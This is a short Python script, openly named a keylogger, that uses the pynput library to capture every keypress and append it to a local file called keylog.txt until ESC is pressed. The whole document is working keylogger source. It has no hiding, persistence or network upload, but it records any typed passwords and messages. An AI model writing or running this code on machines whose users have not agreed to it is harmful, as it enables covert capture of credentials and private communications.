from pynput import keyboard

log_file = "keylog.txt"

def write_to_file(key):
    try:
        # Normal keys
        with open(log_file, "a") as f:
            f.write(key.char)
    except AttributeError:
        # Special keys
        with open(log_file, "a") as f:
            f.write(f" [{key}] ")

def on_press(key):
    write_to_file(key)

    # Stop keylogger when ESC is pressed
    if key == keyboard.Key.esc:
        return False

def main():
    print("Keylogger Started...")
    print("Press ESC to stop logging.")

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

    print("Keylogger Stopped. Logs saved in keylog.txt")


if __name__ == "__main__":
    main()
